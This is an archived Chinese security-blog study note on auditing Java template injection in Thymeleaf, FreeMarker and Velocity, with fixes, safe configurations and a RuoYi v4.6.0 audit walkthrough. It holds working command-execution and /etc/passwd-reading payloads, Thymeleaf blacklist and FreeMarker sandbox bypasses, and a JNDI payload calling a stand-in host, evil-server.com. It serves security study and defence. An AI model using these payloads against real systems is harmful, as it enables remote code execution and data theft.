---
title: java模板注入漏洞审计学习
author: Sherlock
blog_name: Sherlock
blog_url: https://cina666.github.io/
source_url: https://cina666.github.io/2026/01/12/java%E6%A8%A1%E6%9D%BF%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%AE%A1%E8%AE%A1%E5%AD%A6%E4%B9%A0
published_at: '2026-01-12'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- 智商不够
- 勤勉来凑
- 眼神不太好
summary: Thymeleaf模板注入漏洞简介Thymeleaf服务器端模板注入(Server-Side Template Injection, SSTI)漏洞，通常发生在应用程序不安全地使用用户提供的动态输入来构建或解析Thymeleaf模板时。简单来说，就是当你的应用程序将用户可控的数据直接作为Thymeleaf模板的一部分进...
license: 版权归原作者所有
content_hash: sha256:22513f6a871c031b7dd973a03a9f31859339a9f566403d1a7abd0ca877e78197
---

> **原文标题**：java模板注入漏洞审计学习
> **作者 / 博客**：Sherlock（[Sherlock](https://cina666.github.io/)）
> **原文链接**：<https://cina666.github.io/2026/01/12/java%E6%A8%A1%E6%9D%BF%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%AE%A1%E8%AE%A1%E5%AD%A6%E4%B9%A0>
> **发布日期**：2026-01-12 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Thymeleaf模板注入漏洞

## 简介

Thymeleaf服务器端模板注入(Server-Side Template Injection, SSTI)漏洞，通常发生在应用程序不安全地使用用户提供的动态输入来构建或解析Thymeleaf模板时。
简单来说，就是当你的应用程序将用户可控的数据直接作为Thymeleaf模板的一部分进行渲染时，攻击者可以通过精心构造恶意的Thymeleaf表达式作为输入发送给服务器。Thymeleaf引擎在处理这些数据时，会将其误认为是合法的模板指令或表达式，并尝试在服务器端执行这些恶意代码。

## 攻击原理

Thymeleaf强大的表达式语言是其核心特性之一，它允许开发者动态地设置模板中的值、执行逻辑、调用方法等。例如，${user.name}会被替换为用户的名字。
然而，如果攻击者能够控制这个表达式的内容，他们就可以注入恶意的Java代码，让Thymeleaf引擎在服务器上执行。一个经典的例子就是利用Java的反射机制来执行系统命令：

```
${T(java.lang.Runtime).getRuntime().exec('calc')}
```

这个表达式的含义是：

- T(…)：Thymeleaf表达式中的一个特殊语法，用于引用Java类。
- java.lang.Runtime：Java标准库中用于与运行时环境交互的类。
- .getRuntime()：获取Runtime类的单例实例。
- .exec(‘calc’)：调用Runtime实例的exec方法来执行一个系统命令。在这里，它会尝试启动计算器程序(calc命令在Windows上有效)。

如果应用程序没有对用户输入进行严格的验证和过滤，并且将包含此恶意表达式的字符串直接传递给Thymeleaf引擎进行解析，那么calc命令就会在运行应用程序的服务器上被执行。

## 漏洞版本及修复

Thymeleaf 3.0.0至3.0.11版本存在这种模板注入漏洞。这些版本在处理一些动态表达式时可能存在缺陷，允许未经授权的代码执行。

针对Thymeleaf SSTI漏洞，可以采取以下修复和防范措施：

1. **升级Thymeleaf版本**

   这是最根本的解决方法。Thymeleaf在 **3.0.12** 及以后版本中增加了安全检测逻辑（`SpringStandardExpressionUtils`），会检查表达式是否包含危险的`new`关键字或`T(...)`形式的静态方法调用。虽然高版本可能存在绕过方式（如在`T`和类名之间插入空格`T (Runtime)`）
2. **安全的编码实践（治本之策）**

   - **避免用户输入直接参与视图名拼接**：这是最关键的代码审计和开发原则。
   - **使用`@ResponseBody`或`@RestController`**：如果控制器方法只需返回数据而非视图名称，使用这些注解可以避免Spring进行视图解析。
   - **返回重定向视图**：在返回值前明确加上`"redirect:"`，这样会由`RedirectView`处理，而不是Thymeleaf视图解析器。
   - **方法参数中添加`HttpServletResponse`**：当方法参数中包含`HttpServletResponse`时，Spring会认为响应已由应用程序处理，从而跳过视图解析

## POC及一些的绕过姿势

```
${T(java.lang.Runtime).getRuntime().exec("calc.exe")}
$%7bnew%20java.util.Scanner(T(java.lang.Runtime).getRuntime().exec("calc").getInp
utStream()).next()%7d
__$%7bnew%20java.util.Scanner(T(java.lang.Runtime).getRuntime().exec(%22id%22).ge
tInputStream()).next()%7d__::.x
__${}__
```

3.0.15版本绕过可参考：<https://cloud.tencent.com/developer/article/2501660>

Thymeleaf 3.0.15版本中只要检测到`"{"`就会认为存在表达式内容，随后直接抛出异常停止解析来防范模板注入问题，此类场景用于我们URL PATH、Retruen、Fragment等可控的情况下进行，但是如果我们存在对模板文件进行更改、创建、上传等操作的时候我们还可以精心构造恶意的JAVA代码并将其写入模板中，随后触发执行

```
[[${T(ch.qos.logback.core.util.OptionHelper).instantiateByClassName("org.springframework.expression.spel.standard.SpelExpressionParser","".getClass().getSuperclass(),T(ch.qos.logback.core.util.OptionHelper).getClassLoader()).parseExpression("T(java.lang.String).forName('java.lang.Runtime').getRuntime().exec('calc')").getValue()}]] //拿来绕黑名单
```

在Thymeleaf 3.0.15版本之后的模板注入主要集中在黑名单的绕过以及寻找可以更改目标文件的位置，例如：编辑、上传等功能点位

在3.0.12版本中的绕过可参考文章文章：<https://rivers.chaitin.cn/blog/cq950pp0lnechd244ga0>

## RuoYi-v4.6.0

一切的前提肯定要存在themeleaf依赖，该项目依赖版本为3.0.11

对于模板注入的审计步骤：

1、关注是否存在模板文件篡改的问题（偏黑盒）

（1）后端模板文件修改

（2）任意文件上传覆盖模板文件：文件名要可控并且可以实现路径穿越从而进行覆盖

2、关注访问路由解析寻找对于模板文件是否可控（白盒）

```
（1）return "home-" + lang;(CN or EN) //正则表达匹配，关键是要有return和+
（2）return "welcome ::" + section; //直接全局搜索::
```

我们可以查看头像文件上传方法

![image-20260112141700318](https://cina666.github.io/2026/01/12/source/imgs/${fiilname}/image-20260112141700318.png)

跟进去发现有限制文件后缀名

![image-20260112141753788](./images/01.webp)

白名单中允许上传html文件

![image-20260112141824154](./images/02.webp)

但是上传后的文件名会进行随机编码，所以无法进行覆盖

![image-20260112142247724](./images/03.webp)

第一种方式行不通，所以我们需要找找第二种方式是否存在，所以先进行全局搜索`::`

![image-20260112142859819](./images/04.webp)

可以看到符合条件的有四个，我们随便进一个看看具体情况

![image-20260112143030473](./images/05.webp)

也可以看到没有进行任何的过滤处理等等，该路由为post传参`fragment=${T(java.lang.Runtime).getRuntime().exec("calc.exe")}`，构造请求，可以成功实现注入

# FreeMarker模板注入漏洞

## 安全配置

2.3.17版本以后，官方版本提供了三种TemplateClassResolver对类进行解析：
1、UNRESTRICTED_RESOLVER：可以通过`ClassUtil.forName(className)`获取任何类。
2、SAFER_RESOLVER：不能加载`freemarker.template.utility.JythonRuntime`、`freemarker.template.utility.Execute`、`freemarker.template.utility.ObjectConstructor`这三个类。
3、ALLOWS_NOTHING_RESOLVER：不能解析任何类。可通过`freemarker.core.Configurable#setNewBuiltinClassResolver`方法设置TemplateClassResolver，从而限制通过new()函数对`freemarker.template.utility.JythonRuntime`、`freemarker.template.utility.Execute`、`freemarker.template.utility.ObjectConstructor`这三个类的解析

实现FreeMaker模板渲染的核心步骤如下所示：

```java
import freemarker.template.Configuration;
import freemarker.template.Template;
import freemarker.template.TemplateException;
import java.io.IOException;
import java.io.StringWriter;
import java.util.HashMap;
import java.util.Map;

public class FreeMarkerDemo {

    public static void main(String[] args) {
        // 1. 创建并配置FreeMarker核心对象
        Configuration cfg = new Configuration(Configuration.VERSION_2_3_31);
        try {
            // 设置模板文件所在的目录
            cfg.setDirectoryForTemplateLoading(new java.io.File("src/main/resources/templates"));
            // 设置默认字符编码，防止中文乱码
            cfg.setDefaultEncoding("UTF-8");

            // 2. 加载具体的模板文件
            Template template = cfg.getTemplate("hello.ftl");

            // 3. 准备数据模型（通常是一个Map或JavaBean）
            Map<String, Object> dataModel = new HashMap<>();
            dataModel.put("name", "World");
            dataModel.put("currentYear", 2026);

            // 4. 将模板和数据模型结合，渲染输出
            // 使用StringWriter来捕获渲染后的字符串内容
            try (StringWriter writer = new StringWriter()) {
                template.process(dataModel, writer);
                // 输出渲染结果
                System.out.println(writer.toString());
            }

        } catch (IOException | TemplateException e) {
            e.printStackTrace();
        }
    }
}
```

应的模板文件 `hello.ftl`（通常放在 `src/main/resources/templates/`目录下）内容如下

```
<!DOCTYPE html>
<html>
<head>
    <title>FreeMarker Demo</title>
</head>
<body>
    <h1>Hello ${name}!</h1>
    <p>Copyright © ${currentYear}</p>
</body>
</html>
```

如果想要进行安全配置的话，在上面的java代码中可以添加如下内容：

```java
// 禁止解析ObjectConstructor、Execute和JythonRuntime这三个危险类
         cfg.setNewBuiltinClassResolver(TemplateClassResolver.SAFER_RESOLVER);

         // 2. 禁用API内建函数 - 防止通过?api进行反射攻击
         cfg.setAPIBuiltinEnabled(false);

         // 3. 设置HTML输出格式，启用自动转义
         cfg.setOutputFormat(Configuration.HTML_OUTPUT_FORMAT);
```

## POC

### 命令执行POC

1.利用new内置函数执行命令

```
<#assign ex="freemarker.template.utility.Execute"?new()>
${ex("whoami")}
```

`<#assign ex=...>`：这是FreeMarker的赋值指令

2.利用api内置函数执行命令

```
<#assign uri=object?api.class.protectionDomain.codeSource.location.toURI()>
//这行代码的目的是获取当前Java类（object）所在的JAR包或类文件的路径URI
<#assign input=object?api.class.getClassLoader().loadClass("java.lang.Runtime").getMethod("getRuntime").invoke(null).exec("whoami")>
${input?api.waitFor()}
//这行代码只等待进程结束，并没有进一步读取命令输出的具体内容
```

3.利用ObjectConstructor执行命令

```
<#assign obj="freemarker.template.utility.ObjectConstructor"?new()>
<#assign runtime=obj("java.lang.Runtime")>
${runtime.getRuntime().exec("whoami")}
```

### 文件读取POC

1.读取任意文件内容

```
<#assign is=object?api.class.getResourceAsStream("/etc/passwd")>
<#assign br=object?api.class.forName("java.io.BufferedReader")?api.getconstructor(object?api.class.forName("java.io.InputStreamReader")).newInstance(is)>
<#list 1..10000 as i>
	<#assign line=br?api.readLine()!"">
	<#if 1ine?has_content>${line}<#else><#break></#if>
</#list>
```

2.使用FileInputStream读取文件

```
<#assign fis="java.io.FileInputStream"?new("/etc/passwd")>
<#assign isr="java.io.InputStreamReader"?new(fis)>
<#assign br="java.io.BufferedReader"?new(isr)>
<#assign line=br.readLine()>
${line}
```

3.读取文件并输出全部内容

```
<#assign obj="freemarker.template.utility.ObjectConstructor"?new()>
<#assign fr=obj("java.io.FileReader","/etc/passwd")>
<#assign br=obj("java.io.BufferedReader",fr)>
<#list 1..10000 as i>
	<#assign line=br.readLine()!"">
	<#if line?has_content>${line}<#else><#break></#if>
</#list>
```

## 漏洞存在

基本上该种模板注入漏洞存在于后端模板文件修改或上传的功能点，对应跟进去看代码，跟到最后基本就是通过`process()`函数来进行一个渲染，过程中要注意是否有进行一些安全配置

## 沙箱绕过

参考文章：<https://cloud.tencent.com/developer/article/2463939>

> Freemarker存在编辑模板功能时为了防止模板注入通常会使用Configuration.setNewBuiltinClassResolver(TemplateClassResolver)或设置new_builtin_class_resolver来限制内建函数对类的访问(从 2.3.17版开始)，该配置有以下三种参数：
>
> - UNRESTRICTED_RESOLVER：可以通过ClassUtil.forName(String)获得任何类
> - SAFER_RESOLVER：禁止加载ObjectConstructor，Execute和freemarker.template.utility.JythonRuntime这三个类
> - ALLOWS_NOTHING_RESOLVER：禁止解析任何类

### 2.3.30以下

**方式1：绕过class.getClassloader反射加载Execute类**

我们可以使用java.security.protectionDomain的getClassLoader方法来获得类加载器，随后再一步一步反射调用Execute类，此payload构造时需要在数据模型中找到一个作为对象的变量

```
<#assign classloader=<<object>>.class.protectionDomain.classLoader>
<#assign owc=classloader.loadClass("freemarker.template.ObjectWrapper")>
<#assign dwf=owc.getField("DEFAULT_WRAPPER").get(null)>
<#assign ec=classloader.loadClass("freemarker.template.utility.Execute")>
${dwf.newInstance(ec,null)("cmd.exe /c calc")}
```

举个例子，如下如所示，将payload中的object替换为archive插入载荷

![image-20260113142231786](./images/06.webp)

**方式2：Spring Beans可用时直接禁用沙箱**

此payload需要freemarker+spring并设置setExposeSpringMacroHelpers(true)或是application.propertices中配置spring.freemarker.expose-spring-macro-helpers=true

```
<#assign ac=springMacroRequestContext.webApplicationContext>
  <#assign fc=ac.getBean('freeMarkerConfiguration')>
    <#assign dcr=fc.getDefaultConfiguration().getNewBuiltinClassResolver()>
      <#assign VOID=fc.setNewBuiltinClassResolver(dcr)>${"freemarker.template.utility.Execute"?new()("cmd.exe /c calc")}
```

### 2.3.30以上

Freemarker在2.3.30中引入了一个基于MemberAccessPolicy的新沙箱且默认使用DefaultMemberAccessPolicy，但是漏洞的防护需要同时配置NewBuiltinClassResolver，否则用最开始的绕过payload即可攻击

首先查看黑名单文件unsafeMethods.properties文件发现其中并没有对ProtectionDomain.getClassLoader进行任何限制

![image-20260113144349995](./images/07.webp)

紧接着发现在2.3.30以上引入的memberAccessPolicy策略，发现DefaultMemberAccessPolicy有个对应的DefaultMemberAccessPolicy-rules文件，查看DefaultMemberAccessPolicy-rules时可以看到ProtectionDomain.getClassLoader在2.3.30开始已经被block

![image-20260113144534648](./images/08.webp)

@whitelistPolicyAssignable的意思是这个类下面被列出来的方法就是白名单方法，如果前面有#的就不再是白名单方法

但是只要配置中expose-spring-macro-helpers为true，那么就依旧可以执行禁用沙箱的payload

```
<#assign ac=springMacroRequestContext.webApplicationContext>
  <#assign fc=ac.getBean('freeMarkerConfiguration')>
    <#assign dcr=fc.getDefaultConfiguration().getNewBuiltinClassResolver()>
      <#assign VOID=fc.setNewBuiltinClassResolver(dcr)>${"freemarker.template.utility.Execute"?new()("cmd.exe /c calc")}
```

### 总结

如果使用freemarker并给予编辑模版权限，除非freemarker版本在2.3.30及以上并配置new-builtin-class-resolver，否则均可被攻击，即使达到如上条件，如果expose-spring-macro-helpers为true，依然可以执行命令

# Velocity模板注入漏洞

## 解析方法使用

Velocity在实际开发中有两种写法，一种是采用evaluate方法解析，一种是采用merge方法解析

两种方法根据实际是应用场景需求选择，其本质都是对内容进行VTL解析

**`evaluate()`动态解析字符串**

注：下面是java代码

```java
String dynamicTemplate="Hello, $user! Today is $dateTool.format('yyyy-MM-dd')";
VelocityContext context=new VelocityContext();
context.put("user","Alice");
context.put("dateTool",newDateTool());

StringWriter writer=new StringWriter();
Velocity.evaluate(context,writer,"LogTag",dynamicTemplate);//关键方法

System.out.println(writer.toString());
```

输出结果：

```
Hello, Alice! Today is 2026-01-13
```

**错误代码示例：**

```java
String userInput = request.getParameter("name");
// 危险！直接拼接
String template = "Hello, " + userInput;
Velocity.evaluate(context, writer, "log", template);
```

**正确代码示例：**

```java
String userInput = request.getParameter("name");
// 安全：放入 Context
context.put("name", userInput);
String template = "Hello, $name";
Velocity.evaluate(context, writer, "log", template);
```

**`merge()`解析预定义模板**

```java
//适用于：Web页面渲染等固定模板场景
VelocityEngine engine=new VelocityEngine();
engine.init(/*配置见前文*/);

VelocityContext context=new VelocityContext();
context.put("items",Arrays.asList("Apple","Banana"));

Template template=engine.getTemplate("templates/list.vm");//加载文件
StringWriter writer=new StringWriter();
template.merge(context,writer);//关键方法

System.out.println(writer.toString());
```

模板文件

```
<ul>
#foreach($itemin$items)
	<li>$velocityCount.$item</li>
#end
</ul>
```

输出结果

```
<ul>
	<li>1.Apple</li>
	<li>2.Banana</li>
</ul>
```

**使用 SecureUberspector (沙箱机制)**

Velocity 提供了一个安全内省器（Uberspector），可以限制模板中能访问的方法和属性。

在 velocity.properties 中配置：

```
runtime.introspector.uberspect = org.apache.velocity.util.introspection.SecureUberspector
```

SecureUberspector 会禁止访问 java.lang.Class、java.lang.Compiler 等危险类，并禁止反射调用，从而阻止大多数 RCE Payload。

## POC

```
//无回显
#set($e="e")
$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("open -a Calculator")

//有回显
#set($x='')##
#set($rt = $x.class.forName('java.lang.Runtime'))##
#set($chr = $x.class.forName('java.lang.Character'))##
#set($str = $x.class.forName('java.lang.String'))##
#set($ex = $rt.getRuntime().exec('whoami'))##
$ex.waitFor()
#set($out = $ex.getInputStream())##
#foreach($i in [1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end

//有回显
#set($e="exp")
#set($a=$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec($cmd))
#set($input=$e.getClass().forName("java.lang.Process").getMethod("getInputStream").invoke($a))
#set($sc=$e.getClass().forName("java.util.Scanner"))
#set($constructor=$sc.getDeclaredConstructor($e.getClass().forName("java.io.InputStream")))
#set($scan=$constructor.newInstance($input).useDelimiter("\A"))
#if($scan.hasNext())
	$scan.next()
#end
```

## 审计思路

### 普通

1、看是否引入对应的依赖，关注版本是否符合利用<=2.4

2、通过全局搜索.evaluate(或.merge(或.getTemplate(方法查看是否存在使用

3、`Velocity.evaluate(context,writer,"LogTag",dynamicTemplate);`关注dynamicTemplate是否可控，并且没有对输入进行过滤或限制

4、`template.merge(context,writer);`关注实例化的模板文件内容是否可控或可修改

在黑盒测试中，可以通过注入简单的 VTL 语法来判断是否存在 Velocity 注入：

- **算术运算测试**：
  输入：#set($a=10+10)$a
  如果响应中出现 20，则极大概率存在漏洞。
- **字符串测试**：
  输入：#set($x=”test”)$x
  响应：test
- **内置对象测试**：
  输入：$class.inspect 或 $class.type
  查看是否返回类信息。

### 针对 JDK 高版本的限制 (Java 9/11/17+)

在 Java 9 引入模块化系统（JPMS）后，反射受到很大限制。即使 Velocity 有漏洞，JDK 层面可能会拦截跨模块的反射调用（例如禁止访问 `sun.misc.*` 或未导出的包）。

**绕过思路：**
在高版本 JDK 中，攻击者通常转向利用 **Set/Get 方法** 的副作用，而不是直接反射。如果 Context 中存在一个 Bean，它的 setXxx 方法内部存在危险操作（如文件写入、JNDI 查询），攻击者可以直接在模板中通过 `#set($bean.xxx = 'payload')` 触发

**具体攻击实例：利用 JNDI 注入绕过**

假设这是一个基于 Spring Boot 的 Web 应用，使用 Velocity 作为视图层。JDK 版本为 17（限制了深度反射），且 Velocity 配置了 SecureUberspector。

后端代码 (开发者写的漏洞代码)

开发者为了方便在页面上显示数据库连接信息，将一个数据库配置对象放入了 Context，但他没有意识到这个对象的 setDataSource 方法有副作用。

```java
// 假设这是一个简单的数据库配置类
public class DbConfig {
    private String dataSourceUrl;

    public String getDataSourceUrl() {
        return dataSourceUrl;
    }

    // 危险点：这个 set 方法内部触发了 JNDI 查询或者数据库连接
    public void setDataSourceUrl(String url) {
        this.dataSourceUrl = url;
        try {
            // 模拟危险操作：当 URL 被设置时，立即尝试连接或查找资源
            // 在真实场景中，这可能是 log4j 的 logger，或者是 ldap 上下文初始化
            // 这里演示 JNDI 注入
            javax.naming.InitialContext ctx = new javax.naming.InitialContext();
            ctx.lookup(url);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}

// Controller 层
@GetMapping("/hello")
public void hello(HttpServletRequest request, HttpServletResponse response) throws IOException {
    // 1. 准备 Context
    DbConfig config = new DbConfig();
    config.setDataSourceUrl("jdbc:mysql://localhost:3306/db"); // 初始正常值

    VelocityContext context = new VelocityContext();
    context.put("dbInfo", config); // 将 Bean 放入 Context

    // 2. 获取用户输入 (攻击点)
    // 假设攻击者传入 payload: #set($dbInfo.dataSourceUrl = 'ldap://...')
    String templateString = request.getParameter("template");

    // 3. 渲染模板 (触发点)
    StringWriter writer = new StringWriter();

    // ！！！关键方法在这里！！！
    // 参数含义: (Context对象, 输出流, 日志标签, 模板字符串)
    Velocity.evaluate(context, writer, "debug_log", templateString);

    // 4. 返回结果
    response.getWriter().write(writer.toString());
}
```

攻击者视角

攻击者通过 Fuzzing 或者错误回显，发现模板中存在注入点，并且猜测或者通过报错信息得知上下文中存在一个名为 dbInfo 的对象。

**Payload:**

```
#set($dbInfo.dataSourceUrl = "ldap://evil-server.com:1389/Exploit")
```
